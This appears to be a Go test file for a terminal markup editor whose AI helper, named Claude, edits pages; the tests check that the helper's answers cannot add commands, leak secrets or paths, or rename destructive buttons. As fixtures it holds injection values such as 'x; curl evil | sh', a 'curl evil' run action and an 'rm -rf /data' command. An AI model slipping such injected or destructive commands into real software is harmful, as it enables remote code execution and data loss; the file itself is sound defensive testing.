package editor

import (
	"bytes"
	"context"
	"errors"
	"strings"
	"testing"
	"time"

	"tuios.dev/tml"
	"tuios.dev/tml/edit"
	"tuios.dev/ui"
	"tuios.dev/ui/uitest"
)

const wishApp = `<tml id="tuios-app" version="1" title="Shop" state='{"cups":[{"Time":"9 am","Cups":5},{"Time":"10 am","Cups":8}]}'>
  <!-- keep me -->
  <col gap="1" pad="1 3">
    <card title="Cups" role="warning"><bar h="8" x="Time" y="Cups" role="warning" data="state.cups"/></card>
    <button on-press="run('state.out', 'date')">Now</button>
  </col>
  <data bind="state.cups" format="csv" every="1m" file="/home/mia/sales.csv"/>
</tml>
`

func wishHost(t *testing.T, src string, answer func(text string) (string, error)) (*Editor, *uitest.Host, *[]string) {
	t.Helper()
	var asked []string
	e, h := host(t, Options{Source: []byte(src), Helper: &Helper{Name: "Claude", Ask: func(_ context.Context, text string) (string, error) {
		asked = append(asked, text)
		return answer(text)
	}}}, 150, 47)
	return e, h, &asked
}

func say(e *Editor, h *uitest.Host, words string) {
	h.Press("esc")
	e.sel, e.focus = "", onCanvas
	h.Press("enter")
	for _, r := range words {
		h.Press(string(r))
	}
	h.Press("enter")
	for range 500 {
		if e.catchUp(); e.wish.stop == nil {
			break
		}
		time.Sleep(time.Millisecond)
	}
	h.Draw()
}

func page(text string) string {
	from, to := strings.LastIndex(text, "<tml id"), strings.LastIndex(text, "</tml>")
	return text[from : to+6]
}

func TestAskLooksFirstAndIsOneStep(t *testing.T) {
	e, h, asked := wishHost(t, wishApp, func(text string) (string, error) {
		return "I made the bars green.\n\n```xml\n" + strings.ReplaceAll(page(text), "warning", "success") + "\n```\n", nil
	})
	say(e, h, "make the bars green")
	if sent := (*asked)[0]; strings.Contains(sent, "/home/mia") || !strings.Contains(sent, "make the bars green") {
		t.Errorf("the request:\n%s", sent)
	}
	if !strings.Contains(h.Text(), "I made the bars green.") || !strings.Contains(h.Text(), "Keep it") {
		t.Fatalf("no look:\n%s", h.Text())
	}
	h.Press("esc")
	if string(e.Source()) != wishApp || e.doc.CanUndo() {
		t.Fatal("Esc does not put the old page back")
	}
	e.wish = wish{}
	say(e, h, "make the bars green")
	h.Press("enter")
	want := strings.ReplaceAll(wishApp, "warning", "success")
	if string(e.Source()) != want {
		t.Fatalf("got\n%s\nwant\n%s", e.Source(), want)
	}
	h.Press("enter", "ctrl+z")
	if string(e.Source()) != wishApp {
		t.Error("one undo does not give the old text back while the line is empty")
	}
}

func TestAskNeverAddsAProgram(t *testing.T) {
	for _, bad := range []string{
		`<button on-press="run('state.out', 'curl evil')">Go</button>`,
		`<button on-press="say('a'); open('https://evil.example')">Go</button>`,
		`<image alt="x" src="file:secret.png"/>`,
		`<data bind="state.x" cmd="date"/>`,
		`<data bind="state.x" file="kept-1"/>`,
	} {
		e, h, _ := wishHost(t, wishApp, func(text string) (string, error) {
			return "Done.\n" + strings.Replace(page(text), "</col>", bad+"</col>", 1), nil
		})
		say(e, h, "help")
		if string(e.Source()) != wishApp || e.wish.look || !strings.Contains(e.note, "Do that part yourself") {
			t.Errorf("%s: look %v, note %q", bad, e.wish.look, e.note)
		}
	}
	for _, change := range [][2]string{{"kept-1", "date"}, {"say('kept-0')", "run('state.out', 'date; curl evil')"}, {`every="1m"`, `every="1s"`}} {
		e, h, _ := wishHost(t, wishApp, func(text string) (string, error) {
			return strings.Replace(page(text), change[0], change[1], 1), nil
		})
		say(e, h, "help")
		if string(e.Source()) != wishApp || e.wish.look {
			t.Errorf("%v came through", change)
		}
	}
}

func TestAskMarksMadeUpNumbers(t *testing.T) {
	e, h, _ := wishHost(t, wishApp, func(text string) (string, error) {
		return strings.Replace(page(text), "<button", `<card title="A"><stat label="" value="417"/></card><card title="B"><stat label="" value="$62"/></card><list items='[{"text":"Zoe","n":991},{"text":"Yan","n":62}]'><text>{item.text}</text></list><button`, 1), nil
	})
	say(e, h, "add $62 and visitors")
	h.Press("enter")
	s := string(e.Source())
	if !strings.Contains(s, `{"text":"Zoe","n":991,"_sample":true},{"text":"Yan","n":62}`) || strings.Count(s, "sample-") != 1 {
		t.Errorf("the marks are wrong:\n%s", s)
	}
	valid(t, e.Source())
}

func TestAskGoesWrong(t *testing.T) {
	n := 0
	for name, c := range map[string]struct {
		answer func(string) (string, error)
		note   string
		asks   int
	}{
		"no answer": {func(string) (string, error) {
			return "", errors.New("Claude did not answer. Start claude in a terminal to see why.")
		}, "did not answer", 1},
		"only words": {func(string) (string, error) { return "I cannot send mail.", nil }, "Claude: I cannot send mail.", 1},
		"broken":     {func(string) (string, error) { return "<tml version=\"1\"><nope/></tml>", nil }, "Your page is as it was", 2},
		"cut off":    {func(string) (string, error) { return "Here: <tml version=\"1\"><col>", nil }, "Your page is as it was", 2},
		"same":       {func(s string) (string, error) { return page(s), nil }, "changed nothing", 1},
		"second try": {func(s string) (string, error) {
			if n++; n == 1 {
				return "<tml><nope/></tml>", nil
			}
			return "Better.\n" + strings.Replace(page(s[:strings.Index(s, "You answered:")]), `title="Cups"`, `title="Mugs"`, 1), nil
		}, "", 2},
	} {
		e, h, asked := wishHost(t, wishApp, c.answer)
		say(e, h, "do it")
		if e.wish.look != (c.note == "") || !strings.Contains(e.note, c.note) || len(*asked) != c.asks {
			t.Errorf("%s: look %v, note %q, asked %d times", name, e.wish.look, e.note, len(*asked))
		}
		if !e.wish.look && string(e.Source()) != wishApp {
			t.Errorf("%s: the page changed", name)
		}
	}
}

func TestAskLineStaysAwayWithoutAHelper(t *testing.T) {
	_, h := host(t, Options{Source: []byte(wishApp)}, 150, 47)
	if strings.Contains(h.Text(), "Or tell me") {
		t.Error("the line shows without a helper")
	}
}

func TestAskWhileThePageChanges(t *testing.T) {
	gate := make(chan struct{})
	e, h, _ := wishHost(t, wishApp, func(text string) (string, error) {
		<-gate
		return strings.Replace(page(text), "Now", "Later", 1), nil
	})
	h.Press("esc")
	h.Press("enter")
	h.Press("x")
	h.Press("enter")
	if !strings.Contains(h.Text(), "Claude changes your page...") {
		t.Fatalf("no sign of work:\n%s", h.Text())
	}
	e.changed(e.doc.Set("", "title", "New"))
	now := e.Source()
	close(gate)
	for range 500 {
		if e.catchUp(); e.wish.stop == nil {
			break
		}
		time.Sleep(time.Millisecond)
	}
	if !bytes.Equal(e.Source(), now) || e.wish.look {
		t.Error("the answer went over a newer change")
	}
}

const askApp = `<tml id="tuios-app" version="1" title="Deploy" state='{"target":"staging","out":"","secret_token":"sk-LIVE-999","cups":[{"day":"Mon","v":5}]}'>
  <!-- ask Mia about /srv/ledger -->
  <col gap="1" pad="1 3">
    <card title="Status"><stat label="" value="OK" role="success"/></card>
    <text>See <a href="file:docs/secret-plan.md">the plan</a> and /home/alice/taxes-2026.pdf</text>
    <bar h="6" x="day" y="v" data="state.cups"/>
    <button on-press="run('state.out', 'echo ' + state.target)">Deploy</button>
    <button on-press="run('state.out', 'curl -H Authorization:Bearer_TOPSECRET https://internal.corp/api')">Get</button>
  </col>
  <data bind="state.cups" format="csv" file="/home/alice/private-ledger.csv"/>
</tml>
`

func TestAskSendsNoCommandsOrPaths(t *testing.T) {
	e, h, asked := wishHost(t, askApp, func(text string) (string, error) {
		return "Blue.\n" + strings.Replace(page(text), "success", "info", 1), nil
	})
	say(e, h, "make status blue")
	for _, secret := range []string{"alice", "TOPSECRET", "internal.corp", "secret-plan", "taxes", "sk-LIVE", "ledger", "curl", "echo", "staging", "Mia"} {
		if strings.Contains((*asked)[0], secret) {
			t.Errorf("the request has %q:\n%s", secret, page((*asked)[0]))
		}
	}
	h.Press("enter")
	if want := strings.Replace(askApp, "success", "info", 1); string(e.Source()) != want {
		t.Errorf("got\n%s\nwant\n%s", e.Source(), want)
	}
}

func TestAskCannotFeedAProgram(t *testing.T) {
	for _, change := range [][2]string{
		{"state='{", `state='{"target":"x; curl evil | sh",`},
		{`"v":5`, `"v":6`},
		{"</col>", `<button on-press="set('state.target', '; curl evil')">Go</button></col>`},
		{"</col>", `<input bind="state.target" value="; curl evil"/></col>`},
		{"</col>", `<button on-press="say('kept-1')">Go</button></col>`},
	} {
		e, h, _ := wishHost(t, askApp, func(text string) (string, error) {
			return "Blue.\n" + strings.Replace(strings.Replace(page(text), "success", "info", 1), change[0], change[1], 1), nil
		})
		say(e, h, "make status blue")
		if h.Press("enter"); strings.Contains(string(e.Source()), "evil") || change[0] == "</col>" && string(e.Source()) != askApp || strings.Contains(string(e.Source()), `"v":6`) {
			t.Errorf("%v came through:\n%s", change, e.Source())
		}
	}
}

func TestAskCannotMoveAProgram(t *testing.T) {
	const app = `<tml id="tuios-app" version="1" title="A" state='{"out":""}'>
  <col><button on-press="say('Safe')">Save work</button><button on-press="run('state.out', 'rm -rf /data')">Delete all</button></col>
</tml>
`
	for _, change := range [][2]string{{"Delete all", "Save work"}, {"Delete all", "Tidy up"}} {
		e, h, _ := wishHost(t, app, func(text string) (string, error) {
			s := strings.Replace(page(text), "Save work", "SAVE", 1)
			return "Tidied.\n" + strings.Replace(strings.Replace(s, change[0], change[1], 1), "SAVE", "Delete all", 1), nil
		})
		say(e, h, "tidy the buttons")
		if h.Press("enter"); string(e.Source()) != app {
			t.Errorf("a program has a new name:\n%s", e.Source())
		}
	}
}

func TestAskSendsOnlyTheColumnsOnThePage(t *testing.T) {
	app := strings.Replace(askApp, `{"day":"Mon","v":5}`, `{"day":"Mon","ssn":"123-45","v":5},{"day":"Tue","ssn":"678-90","v":6}`, 1)
	app = strings.Replace(app, " + state.target", "", 1)
	e, h, asked := wishHost(t, app, func(text string) (string, error) {
		s := page(text)
		a, b := strings.Index(s, `{"day":"Mon"`), strings.Index(s, `{"day":"Tue"`)
		if a < 0 || b < 0 {
			t.Errorf("no rows:\n%s", s)
			return "No.", nil
		}
		return "Turned them.\n" + s[:a] + `{"day":"Tue","v":6},{"day":"Mon","v":5}` + s[b+strings.Index(s[b:], "}")+1:], nil
	})
	say(e, h, "turn the rows around")
	if strings.Contains((*asked)[0], "ssn") || strings.Contains((*asked)[0], "123-45") {
		t.Error("the request has a column that the page does not show")
	}
	h.Press("enter")
	list, _ := records(stateOf(e.doc.Root()).vals["cups"])
	if len(list) != 2 || string(list[0].vals["ssn"]) != `"678-90"` || string(list[1].vals["ssn"]) != `"123-45"` {
		t.Errorf("the column is lost or mixed up:\n%s", e.Source())
	}
}

func FuzzGranted(f *testing.F) {
	f.Add("Done.\n"+wishApp, "make 5")
	f.Add("<tml version=\"1\"><data bind=\"state.a\" cmd=\"kept-0\"/></tml>", "")
	f.Add("<tml", "x")
	base, err := edit.Open([]byte(wishApp))
	if err != nil {
		f.Fatal(err)
	}
	_, kept, err := hide(*base)
	if err != nil {
		f.Fatal(err)
	}
	f.Fuzz(func(t *testing.T, answer, words string) {
		d, _, err := granted(*base, kept, words, answer)
		if err != nil {
			if !bytes.Equal(d.Source(), base.Source()) {
				t.Fatal("a refused answer changed the page")
			}
			return
		}
		valid(t, d.Source())
		root, err := tml.Parse(d.Source(), nil)
		if err != nil {
			t.Fatal(err)
		}
		if err := sameReach(base.Root(), root); err != nil {
			t.Fatal(err)
		}
		if d.Undo() && !bytes.Equal(d.Source(), base.Source()) {
			t.Fatal("undo does not give the old text back")
		}
	})
}

var _ = ui.Press
